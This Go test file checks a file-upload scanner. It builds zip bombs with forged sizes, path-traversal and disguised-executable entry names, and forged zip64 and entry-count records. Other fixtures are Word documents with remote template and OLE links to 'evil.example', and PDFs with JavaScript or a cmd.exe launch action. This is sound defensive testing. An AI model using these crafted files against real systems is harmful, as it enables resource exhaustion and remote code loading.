package filescan

import (
	"archive/zip"
	"bytes"
	"compress/flate"
	"encoding/binary"
	"hash/crc32"
	"io/fs"
	"strings"
	"testing"
)

var pngBytes = "\x89PNG\r\n\x1a\n" + strings.Repeat("\x00", 64)

const (
	jpgBytes  = "\xff\xd8\xff\xe0\x00\x10JFIF\x00\x01\x01\x00\x00\x01\x00\x01\x00\x00"
	webpBytes = "RIFF\x24\x00\x00\x00WEBPVP8 \x18\x00\x00\x00"
	pdfClean  = "%PDF-1.7\n1 0 obj<<>>endobj\n%%EOF"
)

func pdfWith(body string) []byte {
	return []byte("%PDF-1.7\n1 0 obj<<" + body + ">>endobj\n%%EOF")
}

// mkZip builds a stored zip from name -> content.
func mkZip(t *testing.T, files map[string]string) []byte {
	t.Helper()
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	for name, body := range files {
		w, err := zw.Create(name)
		if err != nil {
			t.Fatal(err)
		}
		if _, err := w.Write([]byte(body)); err != nil {
			t.Fatal(err)
		}
	}
	if err := zw.Close(); err != nil {
		t.Fatal(err)
	}
	return buf.Bytes()
}

// mkZipEncrypted builds a zip whose only entry carries the encryption flag.
func mkZipEncrypted(t *testing.T) []byte {
	t.Helper()
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	w, err := zw.CreateHeader(&zip.FileHeader{Name: "secret.txt", Method: zip.Store, Flags: 0x1})
	if err != nil {
		t.Fatal(err)
	}
	w.Write([]byte("ciphertext"))
	if err := zw.Close(); err != nil {
		t.Fatal(err)
	}
	return buf.Bytes()
}

// mkZipForged writes one deflated entry of `real` zero bytes whose header
// claims `declared` uncompressed bytes.
func mkZipForged(t *testing.T, declared uint64, real int) []byte {
	t.Helper()
	return mkZipForgedAs(t, "bomb.bin", 0, declared, real)
}

// mkZipForgedAs is mkZipForged with a chosen entry name and, when mode is
// non-zero, unix mode / MS-DOS attributes (fs.ModeDir marks it a directory).
func mkZipForgedAs(t *testing.T, name string, mode fs.FileMode, declared uint64, real int) []byte {
	t.Helper()
	var packed bytes.Buffer
	fw, _ := flate.NewWriter(&packed, flate.BestCompression)
	fw.Write(make([]byte, real))
	fw.Close()
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	hdr := &zip.FileHeader{
		Name:               name,
		Method:             zip.Deflate,
		CRC32:              crc32.ChecksumIEEE(make([]byte, real)),
		CompressedSize64:   uint64(packed.Len()),
		UncompressedSize64: declared,
	}
	if mode != 0 {
		hdr.SetMode(mode)
	}
	w, err := zw.CreateRaw(hdr)
	if err != nil {
		t.Fatal(err)
	}
	w.Write(packed.Bytes())
	if err := zw.Close(); err != nil {
		t.Fatal(err)
	}
	return buf.Bytes()
}

// mkZipRawEntry writes one pre-encoded entry (payload is stored as given) whose
// header declares `declared` uncompressed bytes.
func mkZipRawEntry(t *testing.T, name string, method uint16, payload []byte, declared uint64) []byte {
	t.Helper()
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	w, err := zw.CreateRaw(&zip.FileHeader{
		Name:               name,
		Method:             method,
		CompressedSize64:   uint64(len(payload)),
		UncompressedSize64: declared,
	})
	if err != nil {
		t.Fatal(err)
	}
	w.Write(payload)
	if err := zw.Close(); err != nil {
		t.Fatal(err)
	}
	return buf.Bytes()
}

func miniDocx(t *testing.T, extra ...string) []byte {
	files := map[string]string{"[Content_Types].xml": "<Types/>", "word/document.xml": "<w:document/>"}
	for _, e := range extra {
		files[e] = "x"
	}
	return mkZip(t, files)
}

func TestInspect_AllowedFiles_Pass(t *testing.T) {
	cases := map[string][]byte{
		"a.png":  []byte(pngBytes),
		"a.jpg":  []byte(jpgBytes),
		"a.JPEG": []byte(jpgBytes),
		"a.webp": []byte(webpBytes),
		"a.pdf":  []byte(pdfClean),
		"a.zip":  mkZip(t, map[string]string{"README.md": "hi", "src/": "", "src/a.go": "package a"}),
		"a.docx": miniDocx(t),
	}
	for name, data := range cases {
		if v := Inspect(name, data, DefaultZipLimits); v.Reject != RejectNone {
			t.Errorf("%s: rejected %q (%s)", name, v.Reject, v.Detail)
		}
	}
}

func TestInspect_ExtensionMagicMismatch_TypeMismatch(t *testing.T) {
	cases := map[string][]byte{
		"a.png":     mkZip(t, map[string]string{"x": "y"}),
		"a.pdf":     []byte(pngBytes),
		"a.zip":     []byte(pdfClean),
		"a.webp":    []byte(pngBytes),
		"a.pdf ":    []byte(pdfClean), // trailing space: extension is not .pdf
		"empty.png": nil,
		"a.docx":    mkZip(t, map[string]string{"word/document.xml": "<w:document/>"}),                // no [Content_Types].xml
		"b.docx":    mkZip(t, map[string]string{"[Content_Types].xml": "<Types/>", "x.txt": "plain"}), // no word/
		"a.rar":     []byte("Rar!\x1a\x07\x00"),
		"noext":     []byte(pdfClean),
	}
	for name, data := range cases {
		v := Inspect(name, data, DefaultZipLimits)
		if v.Reject != RejectType {
			t.Errorf("%q: got %q (%s), want %q", name, v.Reject, v.Detail, RejectType)
		}
	}
}

func TestInspect_ZipExecutable_Archive(t *testing.T) {
	for _, entry := range []string{
		"tools/setup.exe", "x.pdf.exe", "run.PS1", "a.JAR", "dir/x.lnk", "b.sh",
		// Windows / Python extraction strips trailing dots and spaces; C tools stop at NUL; NTFS streams.
		"evil.exe.", "evil.exe ", "evil.exe. .", "evil.exe\x00", "evil.exe:s", "evil.exe::$DATA",
	} {
		v := Inspect("a.zip", mkZip(t, map[string]string{"README.md": "hi", entry: "MZ"}), DefaultZipLimits)
		if v.Reject != RejectArchive {
			t.Errorf("%q: got %q, want archive", entry, v.Reject)
		}
	}
}

func TestInspect_ZipNestedEncryptedTraversal_Archive(t *testing.T) {
	for _, entry := range []string{"inner.zip", "deep/x.7z", "a.tar", "a.gz", "disk.iso", "../a.txt", "a/../../b.txt", "/etc/x", `a\b.txt`, "C:/x.txt", "d:y.txt", "ctl\x01.txt", "del\x7f.txt", "a:b.txt"} {
		v := Inspect("a.zip", mkZip(t, map[string]string{entry: "x"}), DefaultZipLimits)
		if v.Reject != RejectArchive {
			t.Errorf("%q: got %q, want archive", entry, v.Reject)
		}
	}
	if v := Inspect("a.zip", mkZipEncrypted(t), DefaultZipLimits); v.Reject != RejectArchive {
		t.Errorf("encrypted entry: got %q, want archive", v.Reject)
	}
	if v := Inspect("a.zip", []byte("PK\x03\x04 truncated garbage"), DefaultZipLimits); v.Reject != RejectArchive {
		t.Errorf("corrupt zip: got %q, want archive", v.Reject)
	}
}

func TestInspect_ZipBomb_Archive(t *testing.T) {
	small := ZipLimits{MaxFiles: 1000, MaxTotal: 1 << 20, MaxMember: 1 << 20}
	cases := map[string]struct {
		data []byte
		lim  ZipLimits
	}{
		"header declares 1<<40":              {mkZipForged(t, 1<<40, 1<<10), DefaultZipLimits},
		"honest 2MB zeros over MaxMember":    {mkZip(t, map[string]string{"z": strings.Repeat("\x00", 2<<20)}), small},
		"header lies small, inflates to 2MB": {mkZipForged(t, 10, 2<<20), small},
		"two members over MaxTotal":          {mkZip(t, map[string]string{"a": strings.Repeat("\x00", 600<<10), "b": strings.Repeat("\x00", 600<<10)}), small},
		"too many entries":                   {mkZip(t, map[string]string{"a": "1", "b": "2", "c": "3"}), ZipLimits{MaxFiles: 2, MaxTotal: 1 << 20, MaxMember: 1 << 20}},
	}
	for name, c := range cases {
		if v := Inspect("a.zip", c.data, c.lim); v.Reject != RejectArchive {
			t.Errorf("%s: got %q (%s), want archive", name, v.Reject, v.Detail)
		}
	}
}

// A directory is whatever ends in "/". Directory-looking attributes on a
// normally named entry must not skip the inflate guard.
func TestInspect_ZipDirEntryLiar_Archive(t *testing.T) {
	small := ZipLimits{MaxFiles: 1000, MaxTotal: 1 << 20, MaxMember: 1 << 20}
	var withData bytes.Buffer
	zw := zip.NewWriter(&withData)
	w, _ := zw.CreateRaw(&zip.FileHeader{Name: "d/", Method: zip.Store, CompressedSize64: 5, UncompressedSize64: 5, CRC32: crc32.ChecksumIEEE([]byte("hello"))})
	w.Write([]byte("hello"))
	zw.Close()

	cases := map[string][]byte{
		"S_IFDIR attrs, 10 declared, inflates 2MB": mkZipForgedAs(t, "bomb", fs.ModeDir|0o755, 10, 2<<20),
		"trailing-slash entry carrying data":       withData.Bytes(),
	}
	for name, data := range cases {
		if v := Inspect("a.zip", data, small); v.Reject != RejectArchive {
			t.Errorf("%s: got %q (%s), want archive", name, v.Reject, v.Detail)
		}
	}
}

// Some archivers (Java ZipOutputStream) deflate directory entries: compressed
// size is a few bytes, but the content is empty.
func TestInspect_ZipDeflatedEmptyDir_Pass(t *testing.T) {
	var empty bytes.Buffer
	fw, _ := flate.NewWriter(&empty, flate.DefaultCompression)
	fw.Close()
	zipData := mkZipRawEntry(t, "d/", zip.Deflate, empty.Bytes(), 0)
	if empty.Len() == 0 {
		t.Fatal("fixture should have a non-empty compressed size")
	}
	if v := Inspect("a.zip", zipData, DefaultZipLimits); v.Reject != RejectNone {
		t.Errorf("got %q (%s), want pass", v.Reject, v.Detail)
	}
}

// cdOnlyZip is a zip of n empty central-directory records (46 bytes each, no
// local data) whose end record declares `declared` of them. archive/zip reads
// records until the signature stops matching and compares only the low 16
// bits with the declared count, so a lie of n mod 65536 gets through it.
func cdOnlyZip(n int, declared uint16) []byte {
	var b bytes.Buffer
	b.WriteString("PK\x03\x04") // sniffs as application/zip
	b.Write(make([]byte, 26))
	off := b.Len()
	rec := make([]byte, 46)
	copy(rec, "PK\x01\x02")
	for range n {
		b.Write(rec)
	}
	eocd := make([]byte, 22)
	copy(eocd, "PK\x05\x06")
	binary.LittleEndian.PutUint16(eocd[8:], declared)
	binary.LittleEndian.PutUint16(eocd[10:], declared)
	binary.LittleEndian.PutUint32(eocd[12:], uint32(b.Len()-off))
	binary.LittleEndian.PutUint32(eocd[16:], uint32(off))
	b.Write(eocd)
	return b.Bytes()
}

// toZip64 rewrites a zip written by archive/zip (no comment) into zip64 form:
// a zip64 end record + locator, and sentinels in the classic end record.
func toZip64(t *testing.T, z []byte, count uint64) []byte {
	t.Helper()
	end := len(z) - 22
	if string(z[end:end+4]) != "PK\x05\x06" {
		t.Fatal("fixture has a zip comment")
	}
	le := binary.LittleEndian
	size, off := le.Uint32(z[end+12:]), le.Uint32(z[end+16:])
	out := append([]byte(nil), z[:end]...)
	rec := make([]byte, 56)
	copy(rec, "PK\x06\x06")
	le.PutUint64(rec[4:], 44)
	le.PutUint16(rec[12:], 45)
	le.PutUint16(rec[14:], 45)
	le.PutUint64(rec[24:], count)
	le.PutUint64(rec[32:], count)
	le.PutUint64(rec[40:], uint64(size))
	le.PutUint64(rec[48:], uint64(off))
	loc := make([]byte, 20)
	copy(loc, "PK\x06\x07")
	le.PutUint64(loc[8:], uint64(end))
	le.PutUint32(loc[16:], 1)
	eocd := make([]byte, 22)
	copy(eocd, "PK\x05\x06")
	le.PutUint16(eocd[8:], 0xffff)
	le.PutUint16(eocd[10:], 0xffff)
	le.PutUint32(eocd[12:], 0xffffffff)
	le.PutUint32(eocd[16:], 0xffffffff)
	return append(append(append(out, rec...), loc...), eocd...)
}

// Too many entries must be refused from the raw bytes, before zip.NewReader
// allocates a File per record (~600K empty entries were +127MB of heap).
func TestInspect_ZipTooManyEntries_RejectedWithoutAllocating(t *testing.T) {
	cases := map[string][]byte{
		"declared 60000":               cdOnlyZip(60000, 60000),
		"65539 records, declares 3":    cdOnlyZip(65536+3, 3),
		"zip64 declares 5000":          toZip64(t, mkZip(t, map[string]string{"a.txt": "1"}), 5000),
		"zip64 declares 2^40 (forged)": toZip64(t, mkZip(t, map[string]string{"a.txt": "1"}), 1<<40),
	}
	for name, data := range cases {
		var v Verdict
		allocs := testing.AllocsPerRun(1, func() { v = Inspect("a.zip", data, DefaultZipLimits) })
		if v.Reject != RejectArchive || !strings.Contains(v.Detail, "entries") {
			t.Errorf("%s: got %q (%s), want archive for the entry count", name, v.Reject, v.Detail)
		}
		if allocs > 50 {
			t.Errorf("%s: %v allocations, want the count checked before zip.NewReader", name, allocs)
		}
	}
}

func TestInspect_Zip64SmallArchive_Pass(t *testing.T) {
	data := toZip64(t, mkZip(t, map[string]string{"README.md": "hi", "src/a.go": "package a"}), 2)
	if v := Inspect("a.zip", data, DefaultZipLimits); v.Reject != RejectNone {
		t.Errorf("got %q (%s), want pass", v.Reject, v.Detail)
	}
}

func TestInspect_ZipBrokenEndRecords_Archive(t *testing.T) {
	good := mkZip(t, map[string]string{"a.txt": "1"})
	badLoc := toZip64(t, good, 1)
	binary.LittleEndian.PutUint64(badLoc[len(badLoc)-22-20+8:], 1<<62) // locator points past the file
	noLoc := toZip64(t, good, 1)
	copy(noLoc[len(noLoc)-22-20:], "XXXX") // sentinels but no zip64 locator
	cases := map[string][]byte{
		"no end record":          []byte("PK\x03\x04" + strings.Repeat("\x00", 100)),
		"zip64 locator past EOF": badLoc,
		"zip64 sentinel, no loc": noLoc,
		"truncated end comment":  append(good[:len(good)-2:len(good)-2], 0xff, 0xff),
	}
	for name, data := range cases {
		if v := Inspect("a.zip", data, DefaultZipLimits); v.Reject != RejectArchive {
			t.Errorf("%s: got %q (%s), want archive", name, v.Reject, v.Detail)
		}
	}
}

// ".." is only traversal as a whole path segment (extraction also strips
// trailing dots and spaces, so "... " counts); inside a name it is harmless.
func TestInspect_ZipDotsInsideName_Pass(t *testing.T) {
	for _, entry := range []string{"report..v2.pdf", "docs/a..b/c.txt", "...txt"} {
		if v := Inspect("a.zip", mkZip(t, map[string]string{entry: "x"}), DefaultZipLimits); v.Reject != RejectNone {
			t.Errorf("%q: got %q (%s), want pass", entry, v.Reject, v.Detail)
		}
	}
	for _, entry := range []string{"a/../b.txt", "../x", "a/.../b", "a/.. /b", "x/.."} {
		if v := Inspect("a.zip", mkZip(t, map[string]string{entry: "x"}), DefaultZipLimits); v.Reject != RejectArchive {
			t.Errorf("%q: got %q, want archive", entry, v.Reject)
		}
	}
}

func TestInspect_ZipMoreExecutableTypes_Archive(t *testing.T) {
	for _, entry := range []string{"a.pif", "b.CPL", "c.reg", "d.msp", "e.chm", "f.xll", "g.url", "h.scf", "i.img", "j.vhd", "k.VHDX", "l.msix", "m.appx"} {
		if v := Inspect("a.zip", mkZip(t, map[string]string{entry: "x"}), DefaultZipLimits); v.Reject != RejectArchive {
			t.Errorf("%q: got %q, want archive", entry, v.Reject)
		}
	}
}

const relsHead = `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>` +
	`<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">`

func relsPart(rels ...string) string { return relsHead + strings.Join(rels, "") + `</Relationships>` }

func relOf(kind, target, mode string) string {
	r := `<Relationship Id="rId9" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/` + kind + `" Target="` + target + `"`
	if mode != "" {
		r += ` TargetMode="` + mode + `"`
	}
	return r + `/>`
}

func docxWith(t *testing.T, part, body string) []byte {
	return mkZip(t, map[string]string{"[Content_Types].xml": "<Types/>", "word/document.xml": "<w:document/>", part: body})
}

// Word follows these to a remote target on open (template injection, remote
// OLE / frames / subdocuments). Hyperlinks and internal targets stay allowed.
func TestInspect_DocxExternalRelationship_Active(t *testing.T) {
	for name, data := range map[string][]byte{
		"remote template": docxWith(t, "word/_rels/settings.xml.rels", relsPart(relOf("attachedTemplate", "http://evil.example/t.dotm", "External"))),
		"remote ole":      docxWith(t, "word/_rels/document.xml.rels", relsPart(relOf("hyperlink", "https://a.example", "External"), relOf("oleObject", "\\\\evil\\share\\x.bin", "External"))),
		"remote frame":    docxWith(t, "word/_rels/webSettings.xml.rels", relsPart(relOf("frame", "http://evil.example/f", "External"))),
		"remote subdoc":   docxWith(t, "word/_rels/document.xml.rels", relsPart(relOf("subDocument", "http://evil.example/s.docx", "External"))),
		"unparseable":     docxWith(t, "word/_rels/document.xml.rels", relsHead+`<Relationship Type="x"`),
		"oversized":       docxWith(t, "word/_rels/document.xml.rels", relsPart(strings.Repeat(" ", 1<<20))),
	} {
		if v := Inspect("a.docx", data, DefaultZipLimits); v.Reject != RejectActive {
			t.Errorf("%s: got %q (%s), want active_content", name, v.Reject, v.Detail)
		}
	}
}

func TestInspect_DocxHyperlinksAndInternalRels_Pass(t *testing.T) {
	body := relsPart(relOf("hyperlink", "https://figma.com/file/x", "External"), relOf("attachedTemplate", "Normal.dotm", ""),
		relOf("image", "media/image1.png", ""))
	for name, data := range map[string][]byte{
		"document rels": docxWith(t, "word/_rels/document.xml.rels", body),
		"with BOM":      docxWith(t, "word/_rels/document.xml.rels", "\xef\xbb\xbf"+body),
	} {
		if v := Inspect("a.docx", data, DefaultZipLimits); v.Reject != RejectNone {
			t.Errorf("%s: got %q (%s), want pass", name, v.Reject, v.Detail)
		}
	}
}

func TestInspect_DocxMacro_Macro(t *testing.T) {
	for _, entry := range []string{"word/vbaProject.bin", "word/embeddings/oleObject1.bin", "word/activeX/activeX1.xml"} {
		if v := Inspect("a.docx", miniDocx(t, entry), DefaultZipLimits); v.Reject != RejectMacro {
			t.Errorf("%q: got %q (%s), want macro", entry, v.Reject, v.Detail)
		}
	}
}

func TestInspect_DocxEmbeddedExecutable_Archive(t *testing.T) {
	if v := Inspect("a.docx", miniDocx(t, "word/embeddings/payload.exe"), DefaultZipLimits); v.Reject != RejectArchive {
		t.Errorf("got %q (%s), want archive", v.Reject, v.Detail)
	}
}

func TestInspect_PDFActiveContent_Active(t *testing.T) {
	for _, body := range []string{
		"/S /JavaScript /JS (app.alert(1))",
		"/S/JavaScript/JS(app.alert(1))",
		"/S/Launch/F(cmd.exe)",
		"/Type/Filespec/EF<</F 4 0 R>>/Subtype/EmbeddedFile",
		"/Subtype/RichMedia",
	} {
		if v := Inspect("a.pdf", pdfWith(body), DefaultZipLimits); v.Reject != RejectActive {
			t.Errorf("%q: got %q, want active_content", body, v.Reject)
		}
	}
}

func TestInspect_PDFOpenActionOnly_Pass(t *testing.T) {
	v := Inspect("a.pdf", pdfWith("/OpenAction [3 0 R /Fit]"), DefaultZipLimits)
	if v.Reject != RejectNone {
		t.Errorf("got %q (%s), want pass", v.Reject, v.Detail)
	}
}

func TestInspect_PDFNameLookalike_Pass(t *testing.T) {
	for _, body := range []string{"/JavaScripts 1", "/Launcher 2", "/EmbeddedFiles 3 0 R", "/RichMediaX"} {
		if v := Inspect("a.pdf", pdfWith(body), DefaultZipLimits); v.Reject != RejectNone {
			t.Errorf("%q: got %q, want pass", body, v.Reject)
		}
	}
}

// "/JS" alone is not matched: it is 3 bytes, so compressed streams hit it by chance.
func TestInspect_PDFStreamWithRandomJS_Pass(t *testing.T) {
	pdf := []byte("%PDF-1.7\n1 0 obj<</Length 12>>stream\n\x01\xfe/JS \x00\x9a/JS(\xc3\xa9\nendstream endobj\n%%EOF")
	if v := Inspect("a.pdf", pdf, DefaultZipLimits); v.Reject != RejectNone {
		t.Errorf("got %q (%s), want pass", v.Reject, v.Detail)
	}
}

func TestInspect_Verdict_ReportsDetectedMIME(t *testing.T) {
	if v := Inspect("a.png", []byte(pngBytes), DefaultZipLimits); v.MIME != "image/png" {
		t.Errorf("MIME = %q", v.MIME)
	}
	if v := Inspect("a.pdf", []byte(pngBytes), DefaultZipLimits); v.MIME != "image/png" || v.Detail == "" {
		t.Errorf("mismatch verdict = %+v", v)
	}
	if v := Inspect("a.rar", []byte(pngBytes), DefaultZipLimits); v.MIME != "image/png" || v.Reject != RejectType {
		t.Errorf("extension-not-allowed verdict = %+v", v)
	}
}

func TestAllowedExt_Allowlist_Matches(t *testing.T) {
	for _, n := range []string{"a.pdf", "a.PDF", "a.png", "a.jpg", "a.jpeg", "a.webp", "a.docx", "a.zip", "x.y.Zip"} {
		if !AllowedExt(n) {
			t.Errorf("%q should be allowed", n)
		}
	}
	for _, n := range []string{"a.rar", "a.doc", "a.psd", "a.ai", "a.sketch", "a.fig", "a.svg", "a.docm", "a.exe", "pdf", ""} {
		if AllowedExt(n) {
			t.Errorf("%q should be rejected", n)
		}
	}
}
